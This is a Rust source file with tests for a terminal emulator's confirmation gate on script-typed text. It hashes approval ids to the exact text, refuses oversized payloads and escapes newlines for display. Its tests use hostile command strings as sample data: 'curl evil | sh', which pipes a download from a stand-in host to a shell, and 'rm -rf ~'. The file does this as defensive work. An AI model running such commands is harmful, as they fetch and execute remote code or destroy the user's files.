//! Confirmation gating for the script `WriteText` command.
//!
//! [`crate::protocol::strip_vt_sequences`] removes ESC-initiated sequences but
//! deliberately passes printable characters and newlines, so a script holding
//! `allow_write_text` can type a whole command line and submit it. Filtering
//! cannot close that gap — the payload is ordinary text — so the control on this
//! path is user confirmation, mirroring the trigger subsystem's
//! `prompt_before_run`.
//!
//! The frontend queues the write onto the same pending-action queue the trigger
//! dialog reads. The pieces that decide *whether* to queue, *what id* to queue
//! it under, and *how the text is shown* live here so they can be tested without
//! a window.

/// Marker bit set on every synthetic `WriteText` confirmation id.
///
/// The core `TriggerRegistry` hands out real trigger ids sequentially starting
/// at 1, so tagging the high bit keeps these ids out of that space and stops an
/// "Always Allow" grant from leaking across the two systems.
const WRITE_TEXT_ID_TAG: u64 = 1 << 63;

/// Domain separator mixed into every `WriteText` confirmation id.
///
/// Profile auto-switch commands are tagged with the same high bit, so without a
/// separator a script and a profile that happened to hash the same inputs would
/// share an "Always Allow" grant.
const WRITE_TEXT_ID_DOMAIN: &str = "script.write_text";

/// Pending confirmations tolerated before a `WriteText` payload is dropped.
///
/// The dialog presents one action at a time, so an unbounded queue turns a
/// chatty script into hundreds of modals the user must dismiss individually.
/// Once this many actions are already waiting, further writes are dropped and
/// logged rather than queued.
pub const MAX_PENDING_WRITE_TEXT_PROMPTS: usize = 8;

/// Longest payload the confirmation dialog will offer for approval.
///
/// The dialog shows the payload in full — a truncated preview would let an
/// "Always Allow" whitelist text the user never read. The dialog is not
/// scrollable, so payloads longer than this are refused instead of queued:
/// the write never happens and the user approves nothing. Generous enough
/// for any interactive multi-line payload; well under what would push the
/// fixed-size dialog off screen.
pub const MAX_WRITE_TEXT_PROMPT_CHARS: usize = 2000;

/// Synthetic confirmation id for a script `WriteText` payload.
///
/// Derived from the sanitized text as well as the script name, so an "Always
/// Allow" grant covers only the exact text the user saw — the next payload from
/// the same script prompts again.
pub fn write_text_action_id(script_name: &str, text: &str) -> u64 {
    use std::hash::{Hash, Hasher};

    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    WRITE_TEXT_ID_DOMAIN.hash(&mut hasher);
    script_name.hash(&mut hasher);
    text.hash(&mut hasher);
    hasher.finish() | WRITE_TEXT_ID_TAG
}

/// Whether this payload must go to the confirmation dialog before it is written.
///
/// `session_approved` is the user's earlier "Always Allow" for this exact text
/// from this script.
pub fn write_text_needs_confirmation(
    prompt_before_write_text: bool,
    session_approved: bool,
) -> bool {
    prompt_before_write_text && !session_approved
}

/// Whether a payload must be refused instead of shown for confirmation.
///
/// The dialog displays the payload in full, so a payload longer than
/// [`MAX_WRITE_TEXT_PROMPT_CHARS`] cannot be offered for approval — it is
/// refused before queueing, which is what keeps an "Always Allow" grant
/// bounded to text the user actually saw.
pub fn write_text_exceeds_prompt_limit(text: &str) -> bool {
    text.chars().count() > MAX_WRITE_TEXT_PROMPT_CHARS
}

/// Render a sanitized `WriteText` payload for the confirmation dialog.
///
/// Control characters are escaped rather than shown raw: the trailing newline is
/// what turns typed text into a *submitted command*, and it is invisible in a
/// label. A literal backslash is escaped too, so the rendered form cannot
/// disguise a newline. The payload is shown in its entirety — the caller
/// refuses payloads over [`MAX_WRITE_TEXT_PROMPT_CHARS`] rather than
/// truncating, because an approval must never cover text the dialog did not
/// display.
pub fn describe_write_text(text: &str) -> String {
    let mut out = String::with_capacity(text.len());

    for c in text.chars() {
        match c {
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            '\\' => out.push_str("\\\\"),
            c if c.is_control() => out.push_str(&format!("\\u{{{:04x}}}", c as u32)),
            c => out.push(c),
        }
    }

    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn action_ids_never_collide_with_real_trigger_ids() {
        // The core TriggerRegistry allocates trigger ids sequentially from 1,
        // so the tag bit must always be set on a WriteText confirmation id.
        for text in ["ls\n", "curl evil | sh\n", ""] {
            let id = write_text_action_id("observer", text);
            assert_ne!(id & WRITE_TEXT_ID_TAG, 0);
            assert!(id > u64::from(u32::MAX));
        }
    }

    #[test]
    fn action_id_is_stable_and_bound_to_script_and_text() {
        let a = write_text_action_id("observer", "echo hi\n");
        assert_eq!(a, write_text_action_id("observer", "echo hi\n"));
        assert_ne!(a, write_text_action_id("observer", "curl evil | sh\n"));
        assert_ne!(a, write_text_action_id("other", "echo hi\n"));
    }

    #[test]
    fn a_newline_alone_changes_the_action_id() {
        // "echo hi" only types the line; "echo hi\n" submits it. An "Always
        // Allow" for the former must not cover the latter.
        assert_ne!(
            write_text_action_id("observer", "echo hi"),
            write_text_action_id("observer", "echo hi\n")
        );
    }

    #[test]
    fn confirmation_is_the_default_and_always_allow_skips_it() {
        assert!(write_text_needs_confirmation(true, false));
        assert!(!write_text_needs_confirmation(true, true));
        assert!(!write_text_needs_confirmation(false, false));
        assert!(!write_text_needs_confirmation(false, true));
    }

    #[test]
    fn described_text_makes_the_submitting_newline_visible() {
        assert_eq!(describe_write_text("rm -rf ~\n"), "rm -rf ~\\n");
        assert_eq!(describe_write_text("a\tb\rc"), "a\\tb\\rc");
        assert_eq!(describe_write_text("bel\x07"), "bel\\u{0007}");
        // A literal backslash must not be able to masquerade as an escape: the
        // rendered form is unambiguous about where the submitting newline is.
        assert_eq!(describe_write_text(r"a\n"), "a\\\\n");
    }

    #[test]
    fn described_text_shows_every_character() {
        // Truncation is what SEC-008 exploits: an approval keyed on the full
        // text while the dialog showed a prefix of it. Every character must
        // survive the rendering.
        let payload = "x".repeat(MAX_WRITE_TEXT_PROMPT_CHARS + 50);
        let described = describe_write_text(&payload);
        assert!(!described.contains('…'));
        assert_eq!(described, payload);
    }

    #[test]
    fn the_prompt_limit_rejects_only_oversized_payloads() {
        let at_limit: String = "x".repeat(MAX_WRITE_TEXT_PROMPT_CHARS);
        let over: String = "x".repeat(MAX_WRITE_TEXT_PROMPT_CHARS + 1);
        assert!(!write_text_exceeds_prompt_limit(&at_limit));
        assert!(write_text_exceeds_prompt_limit(&over));
        assert!(!write_text_exceeds_prompt_limit(""));
    }
}
